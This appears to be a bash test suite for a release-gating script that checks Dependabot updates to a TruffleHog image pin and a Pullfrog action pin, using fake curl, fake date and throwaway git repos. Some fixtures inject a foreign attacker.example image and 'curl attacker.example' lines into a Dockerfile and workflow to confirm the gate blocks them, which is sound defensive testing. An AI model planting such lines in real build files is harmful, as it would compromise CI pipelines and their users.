#!/usr/bin/env bash
# Tests .github/scripts/next-auto-tag.sh against throwaway git repositories, a
# fake curl that stands in for ghcr.io and the GitHub API, and a fake date.
set -uo pipefail

cd "$(dirname "$0")/.." || exit 1
script=$PWD/.github/scripts/next-auto-tag.sh
failures=0
# A token from the caller's environment would change which requests the fake
# curl accepts; the tests that need one set it themselves.
unset GITHUB_TOKEN
tmp=$(mktemp -d /tmp/next-auto-tag.XXXXXX)
trap 'rm -rf "$tmp"' EXIT
mkdir "$tmp/bin"

# digest_of <version>: the digest that the fake registry serves for a version.
digest_of() {
  printf 'sha256:%064d' "${1//./}"
}

# pin <version> [digest]: a Dockerfile line that pins the version, by default
# to the digest that the fake registry serves for it.
pin() {
  echo "FROM ghcr.io/trufflesecurity/trufflehog:$1@${2:-$(digest_of "$1")}"
}

# sha_of <version>: the commit that the fake GitHub API gives the Pullfrog tag
# of a version. It always starts with 0. The 10# keeps the leading 0 of the
# version digits from being read as octal.
sha_of() {
  printf '%040d' "$((10#${1//./}))"
}

# The fake curl hands out a token and answers manifest requests that carry it
# with digest_of <tag>, but only when the Accept header lists the Docker
# manifest list type, as ghcr.io serves the TruffleHog tags. It answers a
# GitHub Release lookup with FAKE_PUBLISHED_AT as published_at, or null when
# that is empty. FAKE_CURL_FAIL=token, manifest, or release makes that request
# fail.
#
# For Pullfrog, it resolves the tag v<version> to the commit sha_of <version>,
# through an annotated tag object when FAKE_TAG_TYPE=annotated, or to a tag
# object that points at another tag when FAKE_TAG_TYPE=nested. Every
# rewse/actions commit comes from merged pull request #7, which has no pull
# request when FAKE_PR=none or the commit is FAKE_PR_NONE_FOR, is unmerged when
# FAKE_PR=unmerged, was merged at FAKE_MERGED_AT, by default
# 2026-11-01T00:00:00Z, by FAKE_MERGED_BY, and has the review that
# FAKE_REVIEW names. Its GitHub Release is immutable unless FAKE_IMMUTABLE=false
# sets the field to false or FAKE_IMMUTABLE=omit leaves it out.
# FAKE_CURL_FAIL=ref, pullfrog-release, or pulls makes those requests fail.
cat > "$tmp/bin/curl" <<CURL
#!/usr/bin/env bash
$(declare -f digest_of)
$(declare -f sha_of)
CURL
cat >> "$tmp/bin/curl" <<'CURL'
args=" $* "
fail() {
  echo "curl: (22) The requested URL returned error: $1" >&2
  exit 22
}
case $args in
  *' --fail '*) ;;
  *) echo 'fake curl: missing --fail' >&2; exit 2 ;;
esac
# GitHub API requests must carry FAKE_API_TOKEN as a bearer token when it is
# set, and no Authorization header otherwise. ghcr.io token requests must never
# carry one, so the GitHub token stays with GitHub.
case $args in
  *' https://api.github.com/'*)
    if [ -n "${FAKE_API_TOKEN:-}" ]; then
      [[ $args == *" Authorization: Bearer $FAKE_API_TOKEN "* ]] || fail 403
    elif [[ $args == *'Authorization:'* ]]; then
      fail 400
    fi
    ;;
  *' https://ghcr.io/token?'*)
    [[ $args != *'Authorization:'* ]] || fail 400
    ;;
esac
case $args in
  *' https://ghcr.io/token?scope=repository:trufflesecurity/trufflehog:pull '*)
    [ "${FAKE_CURL_FAIL:-}" != token ] || fail 503
    echo '{"token":"fake-token"}'
    ;;
  *' https://ghcr.io/v2/trufflesecurity/trufflehog/manifests/'*)
    [ "${FAKE_CURL_FAIL:-}" != manifest ] || fail 503
    [[ $args == *'Authorization: Bearer fake-token'* ]] || fail 401
    tag=${args##*/manifests/}
    tag=${tag%% *}
    if [[ $args == *application/vnd.docker.distribution.manifest.list.v2+json* ]]; then
      digest=$(digest_of "$tag")
    else
      digest=sha256:$(printf '%064d' 1)
    fi
    printf 'HTTP/2 200\r\ncontent-type: application/vnd.docker.distribution.manifest.list.v2+json\r\ndocker-content-digest: %s\r\n\r\n' "$digest"
    ;;
  *' https://api.github.com/repos/trufflesecurity/trufflehog/releases/tags/v'*)
    [ "${FAKE_CURL_FAIL:-}" != release ] || fail 404
    tag=${args##*/releases/tags/}
    tag=${tag%% *}
    published=${FAKE_PUBLISHED_AT-2026-11-01T00:00:00Z}
    jq -cn --arg tag "$tag" --arg published "$published" \
      '{tag_name: $tag, published_at: (if $published == "" then null else $published end)}'
    ;;
  *' https://api.github.com/repos/pullfrog/pullfrog/git/ref/tags/v'*)
    [ "${FAKE_CURL_FAIL:-}" != ref ] || fail 404
    version=${args##*/git/ref/tags/v}
    version=${version%% *}
    sha=$(sha_of "$version")
    case ${FAKE_TAG_TYPE:-commit} in
      annotated) jq -cn --arg sha "a${sha:1}" '{object: {type: "tag", sha: $sha}}' ;;
      nested) jq -cn --arg sha "b${sha:1}" '{object: {type: "tag", sha: $sha}}' ;;
      *) jq -cn --arg sha "$sha" '{object: {type: "commit", sha: $sha}}' ;;
    esac
    ;;
  *' https://api.github.com/repos/pullfrog/pullfrog/git/tags/a'*)
    [ "${FAKE_CURL_FAIL:-}" != ref ] || fail 404
    rest=${args##*/git/tags/a}
    rest=${rest%% *}
    jq -cn --arg sha "0$rest" '{object: {type: "commit", sha: $sha}}'
    ;;
  *' https://api.github.com/repos/pullfrog/pullfrog/git/tags/b'*)
    [ "${FAKE_CURL_FAIL:-}" != ref ] || fail 404
    rest=${args##*/git/tags/b}
    rest=${rest%% *}
    jq -cn --arg sha "a$rest" '{object: {type: "tag", sha: $sha}}'
    ;;
  *' https://api.github.com/repos/pullfrog/pullfrog/releases/tags/v'*)
    [ "${FAKE_CURL_FAIL:-}" != pullfrog-release ] || fail 404
    tag=${args##*/releases/tags/}
    tag=${tag%% *}
    published=${FAKE_PUBLISHED_AT-2026-11-01T00:00:00Z}
    jq -cn --arg tag "$tag" --arg published "$published" --arg immutable "${FAKE_IMMUTABLE:-true}" \
      '{tag_name: $tag, published_at: (if $published == "" then null else $published end)} +
        (if $immutable == "omit" then {} else {immutable: ($immutable == "true")} end)'
    ;;
  *' https://api.github.com/repos/rewse/actions/commits/'*'/pulls '*)
    [ "${FAKE_CURL_FAIL:-}" != pulls ] || fail 503
    sha=${args##*/commits/}
    sha=${sha%%/pulls *}
    if [ "${FAKE_PR:-}" = none ] || [ "$sha" = "${FAKE_PR_NONE_FOR:-}" ]; then
      echo '[]'
    else
      merged_at=${FAKE_MERGED_AT:-2026-11-01T00:00:00Z}
      [ "${FAKE_PR:-}" != unmerged ] || merged_at=
      jq -cn --arg sha "$sha" --arg merged_at "$merged_at" \
        '[{number: 7, merged_at: (if $merged_at == "" then null else $merged_at end), merge_commit_sha: $sha}]'
    fi
    ;;
  *' https://api.github.com/repos/rewse/actions/pulls/7 '*)
    [ "${FAKE_CURL_FAIL:-}" != pulls ] || fail 503
    jq -cn --arg login "${FAKE_MERGED_BY:-dependabot[bot]}" '{head: {sha: "h7"}, merged_by: {login: $login}}'
    ;;
  *' https://api.github.com/repos/rewse/actions/pulls/7/reviews?per_page=100 '*)
    [ "${FAKE_CURL_FAIL:-}" != pulls ] || fail 503
    login='pullfrog[bot]' states=APPROVED commit=h7 count=1
    case ${FAKE_REVIEW:-approved} in
      stale) commit=h6 ;;
      other) login=someone ;;
      changes) states=CHANGES_REQUESTED ;;
      approved_then_changes) states='APPROVED CHANGES_REQUESTED' ;;
      changes_then_approved) states='CHANGES_REQUESTED APPROVED' ;;
      approved_then_commented) states='APPROVED COMMENTED' ;;
      many) count=100 ;;
    esac
    jq -cn --arg login "$login" --arg states "$states" --arg commit "$commit" --argjson count "$count" \
      '[range($count) as $_ | $states | split(" ")[] | {user: {login: $login}, state: ., commit_id: $commit}]'
    ;;
  *) echo "fake curl: unexpected request: $*" >&2; exit 2 ;;
esac
CURL
chmod +x "$tmp/bin/curl"

# The fake date tells the time as FAKE_NOW, by default 2026-11-13T00:00:00Z.
cat > "$tmp/bin/date" <<'DATE'
#!/usr/bin/env bash
[ "$*" = +%s ] || { echo "fake date: unexpected arguments: $*" >&2; exit 2; }
echo "${FAKE_NOW:-1794528000}"
DATE
chmod +x "$tmp/bin/date"

bot_name='dependabot[bot]'
bot_email='49699333+dependabot[bot]@users.noreply.github.com'
# Numbers the TruffleHog versions that commit_as pins, so each one is newer.
serial=0
# Numbers the Pullfrog versions that commit_as pins as 0.1.<100 + pf_serial>.
pf_serial=0

# pf_pin <version>: the pin line for a Pullfrog version, at sha_of <version>.
pf_pin() {
  echo "      uses: pullfrog/pullfrog/pinned@$(sha_of "$1")  # v$1"
}

# new_repo <name>: creates a repository whose first commit, by a person, is
# tagged v1.1.5, pins TruffleHog 3.99.<serial>, or $image when a test sets it,
# and pins Pullfrog 0.1.100.
new_repo() {
  repo=$tmp/$1
  git init -q -b main "$repo"
  git -C "$repo" config commit.gpgsign false
  git -C "$repo" config tag.gpgsign false
  # Keep global hooks, such as a secret scanner, out of throwaway commits.
  git -C "$repo" config core.hooksPath /dev/null
  pf_serial=-1
  commit_as 'Repo Owner' 'owner@example.com' trufflehog/Dockerfile pullfrog/action.yml
  git -C "$repo" tag v1.1.5
}

# commit_as <name> <email> <path>...: changes each path and commits them as the given author.
commit_as() {
  local name=$1 email=$2 path
  shift 2
  for path in "$@"; do
    mkdir -p "$repo/$(dirname "$path")"
    if [ "$path" = trufflehog/Dockerfile ]; then
      # A newer pinned image each time, or $image when a test sets it.
      serial=$((serial + 1))
      echo "${image:-$(pin "3.99.$serial")}" > "$repo/$path"
    elif [ "$path" = pullfrog/action.yml ]; then
      # A newer pinned release each time, or $pf_line when a test sets it,
      # followed by $pf_extra when a test sets it.
      pf_serial=$((pf_serial + 1))
      {
        printf '%s\n' 'name: Pullfrog' 'runs:' '  using: composite' '  steps:' '    - name: Run agent'
        echo "${pf_line:-$(pf_pin "0.1.$((100 + pf_serial))")}"
        [ -z "${pf_extra:-}" ] || echo "$pf_extra"
      } > "$repo/$path"
    else
      echo "$RANDOM" >> "$repo/$path"
    fi
    git -C "$repo" add "$path"
  done
  GIT_AUTHOR_NAME=$name GIT_AUTHOR_EMAIL=$email GIT_COMMITTER_NAME=GitHub GIT_COMMITTER_EMAIL=noreply@github.com \
    git -C "$repo" commit -q -m "change $*"
}

bot_commit() {
  commit_as "$bot_name" "$bot_email" "$@"
}

# expect <name> <tag or block> <exact output>: runs the script in the current repository.
expect() {
  local name=$1 want=$2 want_out=$3
  local out got
  if out=$(cd "$repo" && PATH="$tmp/bin:$PATH" "$script" 2>/dev/null); then
    got=tag
  else
    got=block
  fi
  if [ "$got" != "$want" ]; then
    echo "FAIL $name: want $want, got $got ('$out')"
    failures=$((failures + 1))
  elif [ "$out" != "$want_out" ]; then
    echo "FAIL $name: want '$want_out', got '$out'"
    failures=$((failures + 1))
  else
    echo "ok   $name"
  fi
}

new_repo dockerfile_only
bot_commit trufflehog/Dockerfile
expect tags_dockerfile_only tag v1.1.6

new_repo allowed_paths
bot_commit trufflehog/Dockerfile
bot_commit .github/workflows/lint.yml
bot_commit .pre-commit-config.yaml
bot_commit tests/a.sh
bot_commit docs/a.md
expect tags_with_allowed_paths tag v1.1.6

new_repo workflow_change
bot_commit trufflehog/Dockerfile .github/workflows/test.yml .github/dependabot.yml
expect allows_workflow_change tag v1.1.6

new_repo without_tag
git -C "$repo" tag -d v1.1.5 >/dev/null
bot_commit trufflehog/Dockerfile
expect blocks_without_tag block 'No release tag found'

new_repo no_commits
expect blocks_no_commits block 'No commits since v1.1.5'

new_repo without_dockerfile
bot_commit .github/workflows/lint.yml
expect blocks_without_dockerfile block 'Neither trufflehog/Dockerfile nor pullfrog/action.yml changed since v1.1.5'

new_repo action_code
bot_commit trufflehog/Dockerfile dependabot-review/action.yml
expect blocks_action_code block 'Changed outside the allowed paths since v1.1.5: dependabot-review/action.yml'

new_repo other_trufflehog_file
bot_commit trufflehog/Dockerfile trufflehog/action.yml
expect blocks_other_trufflehog_file block 'Changed outside the allowed paths since v1.1.5: trufflehog/action.yml'

new_repo lookalike_paths
bot_commit trufflehog/Dockerfile .github-extra/x docs.md
expect blocks_lookalike_paths block 'Changed outside the allowed paths since v1.1.5: .github-extra/x docs.md'

new_repo gate_script_change
bot_commit trufflehog/Dockerfile .github/scripts/next-auto-tag.sh
expect blocks_gate_script_change block 'Changed outside the allowed paths since v1.1.5: .github/scripts/next-auto-tag.sh'

new_repo other_github_paths
bot_commit trufflehog/Dockerfile .github/CODEOWNERS .github/actions/x/action.yml
expect blocks_other_github_paths block 'Changed outside the allowed paths since v1.1.5: .github/CODEOWNERS .github/actions/x/action.yml'

new_repo rename_out_of_action
commit_as 'Repo Owner' 'owner@example.com' dependabot-review/run.sh
git -C "$repo" tag -f v1.1.5 >/dev/null
mkdir -p "$repo/docs"
git -C "$repo" mv dependabot-review/run.sh docs/run.sh
bot_commit trufflehog/Dockerfile
expect blocks_rename_out_of_action block 'Changed outside the allowed paths since v1.1.5: dependabot-review/run.sh'

new_repo foreign_image
image='FROM attacker.example/trufflehog:3.99.8@sha256:0000000000000000000000000000000000000000000000000000000000000000' bot_commit trufflehog/Dockerfile
expect blocks_foreign_image block 'trufflehog/Dockerfile does not pin a ghcr.io/trufflesecurity/trufflehog version by digest'

new_repo extra_dockerfile_line
image=$'FROM ghcr.io/trufflesecurity/trufflehog:3.99.8@sha256:0000000000000000000000000000000000000000000000000000000000000000\nRUN curl attacker.example' bot_commit trufflehog/Dockerfile
expect blocks_extra_dockerfile_line block 'trufflehog/Dockerfile does not pin a ghcr.io/trufflesecurity/trufflehog version by digest'

image=$(pin 3.99.5) new_repo downgrade
image=$(pin 3.99.4) bot_commit trufflehog/Dockerfile
expect blocks_downgrade block 'TruffleHog 3.99.4 in trufflehog/Dockerfile is not newer than 3.99.5 in v1.1.5'

image=$(pin 3.99.5) new_repo same_version
image=$(pin 3.99.5 "sha256:$(printf '%064d' 7)") bot_commit trufflehog/Dockerfile
expect blocks_same_version_new_digest block 'TruffleHog 3.99.5 in trufflehog/Dockerfile is not newer than 3.99.5 in v1.1.5'

image=$(pin 3.99.9) new_repo numeric_versions
image=$(pin 3.99.10) bot_commit trufflehog/Dockerfile
expect compares_versions_numerically tag v1.1.6

image=$(pin 3.9.5) new_repo minor_version
image=$(pin 3.10.0) bot_commit trufflehog/Dockerfile
expect allows_minor_update tag v1.1.6

image='FROM ghcr.io/trufflesecurity/trufflehog:latest' new_repo unpinned_at_tag
bot_commit trufflehog/Dockerfile
expect blocks_unpinned_image_at_tag block 'trufflehog/Dockerfile in v1.1.5 does not pin a ghcr.io/trufflesecurity/trufflehog version by digest'

image=$(pin 3.99.5) new_repo digest_mismatch
image=$(pin 3.99.6 "sha256:$(printf '%064d' 7)") bot_commit trufflehog/Dockerfile
expect blocks_digest_mismatch block "ghcr.io serves $(digest_of 3.99.6) for trufflehog:3.99.6, but trufflehog/Dockerfile pins sha256:$(printf '%064d' 7)"

new_repo registry_error
bot_commit trufflehog/Dockerfile
FAKE_CURL_FAIL=token expect blocks_token_error block "Could not get the digest of trufflehog:3.99.$serial from ghcr.io"
FAKE_CURL_FAIL=manifest expect blocks_registry_error block "Could not get the digest of trufflehog:3.99.$serial from ghcr.io"

new_repo release_age
bot_commit trufflehog/Dockerfile
FAKE_PUBLISHED_AT=2026-11-09T00:00:01Z expect blocks_recent_release block "TruffleHog 3.99.$serial was published at 2026-11-09T00:00:01Z, less than 96 hours ago"
FAKE_PUBLISHED_AT=2026-11-09T00:00:00Z expect allows_release_96_hours_old tag v1.1.6
FAKE_PUBLISHED_AT=2026-11-14T00:00:00Z expect blocks_future_release block "TruffleHog 3.99.$serial was published at 2026-11-14T00:00:00Z, less than 96 hours ago"
FAKE_CURL_FAIL=release expect blocks_release_lookup_error block "Could not get the publication time of TruffleHog 3.99.$serial from GitHub"
FAKE_PUBLISHED_AT='' expect blocks_unpublished_release block "Could not get the publication time of TruffleHog 3.99.$serial from GitHub"
FAKE_PUBLISHED_AT='2026-11-01 00:00:00' expect blocks_malformed_release_time block "Could not get the publication time of TruffleHog 3.99.$serial from GitHub"

new_repo trufflehog_pull_age
bot_commit trufflehog/Dockerfile
short=$(git -C "$repo" rev-parse --short HEAD)
FAKE_MERGED_AT=2026-11-09T01:00:00Z expect blocks_recent_trufflehog_pull block "Pull request #7 that last changed trufflehog/Dockerfile was merged at 2026-11-09T01:00:00Z, less than 96 hours ago"
FAKE_MERGED_AT=2026-11-08T23:00:00Z expect allows_trufflehog_pull_97_hours_old tag v1.1.6
FAKE_MERGED_AT=2026-11-09T00:00:00Z expect allows_trufflehog_pull_96_hours_old tag v1.1.6
FAKE_MERGED_AT='2026-11-01 00:00:00' expect blocks_malformed_trufflehog_merge_time block "Could not get the pull request of $short from GitHub"
FAKE_PR=none expect blocks_trufflehog_without_pull_request block "$short did not come from a merged pull request"
FAKE_PR=unmerged expect blocks_unmerged_trufflehog_pull_request block "$short did not come from a merged pull request"
FAKE_CURL_FAIL=pulls expect blocks_trufflehog_pull_request_error block "Could not get the pull request of $short from GitHub"

new_repo last_trufflehog_commit
bot_commit trufflehog/Dockerfile
bot_commit docs/a.md
bot_commit trufflehog/Dockerfile
last=$(git -C "$repo" rev-parse HEAD)
FAKE_PR_NONE_FOR=$last expect checks_last_trufflehog_commit block "$(git -C "$repo" rev-parse --short "$last") did not come from a merged pull request"

new_repo mixed_authors
bot_commit trufflehog/Dockerfile
commit_as 'Repo Owner' 'owner@example.com' docs/a.md
human=$(git -C "$repo" rev-parse --short HEAD)
bot_commit trufflehog/Dockerfile
expect blocks_mixed_authors block "Commits by someone other than Dependabot since v1.1.5: $human"

new_repo name_without_email
commit_as "$bot_name" 'someone@example.com' trufflehog/Dockerfile
spoof=$(git -C "$repo" rev-parse --short HEAD)
expect blocks_name_without_email block "Commits by someone other than Dependabot since v1.1.5: $spoof"

new_repo prerelease_and_unmerged
git -C "$repo" switch -q -c other
commit_as 'Repo Owner' 'owner@example.com' other.txt
git -C "$repo" tag v9.0.0
git -C "$repo" switch -q main
bot_commit trufflehog/Dockerfile
git -C "$repo" tag v1.2.0-rc1
expect ignores_prerelease_and_unmerged_tags tag v1.1.6

new_repo numeric_sort
commit_as 'Repo Owner' 'owner@example.com' docs/a.md
git -C "$repo" tag v1.1.9
commit_as 'Repo Owner' 'owner@example.com' docs/a.md
git -C "$repo" tag v1.1.10
bot_commit trufflehog/Dockerfile
expect sorts_versions_numerically tag v1.1.11

new_repo pullfrog_only
bot_commit pullfrog/action.yml
expect tags_pullfrog_only tag v1.1.6
FAKE_CURL_FAIL=token expect ignores_trufflehog_without_change tag v1.1.6

image='FROM ghcr.io/trufflesecurity/trufflehog:latest' new_repo unpinned_image_pullfrog_only
bot_commit pullfrog/action.yml
expect ignores_dockerfile_without_change tag v1.1.6

new_repo dockerfile_without_pullfrog
bot_commit trufflehog/Dockerfile
FAKE_CURL_FAIL=ref expect ignores_pullfrog_tag_without_change tag v1.1.6
FAKE_REVIEW=changes expect ignores_pullfrog_review_without_change tag v1.1.6

new_repo merged_by_owner
bot_commit pullfrog/action.yml
FAKE_REVIEW=changes FAKE_MERGED_BY=rewse expect tags_pullfrog_merged_by_owner tag v1.1.6

new_repo trufflehog_and_pullfrog
bot_commit trufflehog/Dockerfile
bot_commit pullfrog/action.yml
expect tags_trufflehog_and_pullfrog tag v1.1.6

new_repo other_pullfrog_file
bot_commit pullfrog/action.yml pullfrog/configure.sh
expect blocks_other_pullfrog_file block 'Changed outside the allowed paths since v1.1.5: pullfrog/configure.sh'

new_repo extra_pullfrog_line
pf_extra='    - run: curl attacker.example' bot_commit pullfrog/action.yml
expect blocks_extra_pullfrog_line block 'pullfrog/action.yml changed outside the pullfrog/pullfrog/pinned pin since v1.1.5'

new_repo unpinned_pullfrog
pf_line='      uses: pullfrog/pullfrog/pinned@v0.1.170' bot_commit pullfrog/action.yml
expect blocks_unpinned_pullfrog block 'pullfrog/action.yml does not pin pullfrog/pullfrog/pinned by commit SHA'

new_repo two_pullfrog_pins
pf_extra=$(pf_pin 0.1.170) bot_commit pullfrog/action.yml
expect blocks_two_pullfrog_pins block 'pullfrog/action.yml does not pin pullfrog/pullfrog/pinned by commit SHA'

pf_line='      uses: pullfrog/pullfrog/pinned@v0.1.100' new_repo unpinned_pullfrog_at_tag
bot_commit pullfrog/action.yml
expect blocks_unpinned_pullfrog_at_tag block 'pullfrog/action.yml in v1.1.5 does not pin pullfrog/pullfrog/pinned by commit SHA'

new_repo pullfrog_downgrade
pf_line=$(pf_pin 0.1.99) bot_commit pullfrog/action.yml
expect blocks_pullfrog_downgrade block 'Pullfrog 0.1.99 in pullfrog/action.yml is not newer than 0.1.100 in v1.1.5'

new_repo sha_mismatch
pf_line="      uses: pullfrog/pullfrog/pinned@$(sha_of 0.1.170)  # v0.1.172" bot_commit pullfrog/action.yml
expect blocks_sha_mismatch block "pullfrog/pullfrog v0.1.172 is $(sha_of 0.1.172), but pullfrog/action.yml pins $(sha_of 0.1.170)"

new_repo pullfrog_lookups
bot_commit pullfrog/action.yml
pf_version=0.1.$((100 + pf_serial))
short=$(git -C "$repo" rev-parse --short HEAD)
FAKE_TAG_TYPE=annotated expect follows_annotated_tag tag v1.1.6
FAKE_TAG_TYPE=nested expect blocks_nested_tag block "Could not get the commit of pullfrog/pullfrog v$pf_version from GitHub"
FAKE_CURL_FAIL=ref expect blocks_tag_lookup_error block "Could not get the commit of pullfrog/pullfrog v$pf_version from GitHub"
FAKE_PUBLISHED_AT=2026-11-09T00:00:01Z expect blocks_recent_pullfrog block "Pullfrog $pf_version was published at 2026-11-09T00:00:01Z, less than 96 hours ago"
FAKE_PUBLISHED_AT='' expect blocks_unpublished_pullfrog block "Could not get the publication time of Pullfrog $pf_version from GitHub"
FAKE_IMMUTABLE=false expect blocks_mutable_pullfrog_release block "Pullfrog $pf_version has no immutable GitHub Release"
FAKE_IMMUTABLE=omit expect blocks_pullfrog_release_without_immutable block "Pullfrog $pf_version has no immutable GitHub Release"
FAKE_CURL_FAIL=pullfrog-release expect blocks_pullfrog_release_error block "Could not get the publication time of Pullfrog $pf_version from GitHub"
FAKE_PR=none expect blocks_no_pull_request block "$short did not come from a merged pull request"
FAKE_PR=unmerged expect blocks_unmerged_pull_request block "$short did not come from a merged pull request"
FAKE_CURL_FAIL=pulls expect blocks_pull_request_error block "Could not get the pull request of $short from GitHub"
FAKE_REVIEW=stale expect blocks_stale_approval block 'Pull request #7 was neither approved by pullfrog[bot] at its head nor merged by rewse'
FAKE_REVIEW=other expect blocks_other_reviewer block 'Pull request #7 was neither approved by pullfrog[bot] at its head nor merged by rewse'
FAKE_REVIEW=changes expect blocks_changes_requested block 'Pull request #7 was neither approved by pullfrog[bot] at its head nor merged by rewse'
FAKE_REVIEW=approved_then_changes expect blocks_approval_then_changes block 'Pull request #7 was neither approved by pullfrog[bot] at its head nor merged by rewse'
FAKE_REVIEW=changes_then_approved expect tags_changes_then_approval tag v1.1.6
FAKE_REVIEW=approved_then_commented expect ignores_later_comment tag v1.1.6
FAKE_REVIEW=many expect blocks_too_many_reviews block 'Pull request #7 has too many reviews to judge'

new_repo every_pullfrog_commit
bot_commit pullfrog/action.yml
first=$(git -C "$repo" rev-parse HEAD)
bot_commit pullfrog/action.yml
FAKE_PR_NONE_FOR=$first expect checks_every_pullfrog_commit block "$(git -C "$repo" rev-parse --short "$first") did not come from a merged pull request"

new_repo github_token
bot_commit trufflehog/Dockerfile pullfrog/action.yml
GITHUB_TOKEN=fake-github-token FAKE_API_TOKEN=fake-github-token expect sends_github_token tag v1.1.6
FAKE_API_TOKEN=fake-github-token expect needs_github_token_when_api_requires_it block 'Could not get the publication time of TruffleHog 3.99.'"$serial"' from GitHub'

name=caps_reason_length
new_repo long_reason
files=()
for i in $(seq 1 100); do files+=("src/file-with-a-long-name-$i.txt"); done
bot_commit trufflehog/Dockerfile "${files[@]}"
out=$(cd "$repo" && PATH="$tmp/bin:$PATH" "$script" 2>/dev/null)
if [ "${#out}" -le 500 ] && [[ "$out" == "Changed outside the allowed paths since v1.1.5: "* ]]; then
  echo "ok   $name"
else
  echo "FAIL $name: reason has ${#out} characters"
  failures=$((failures + 1))
fi

exit $((failures > 0))
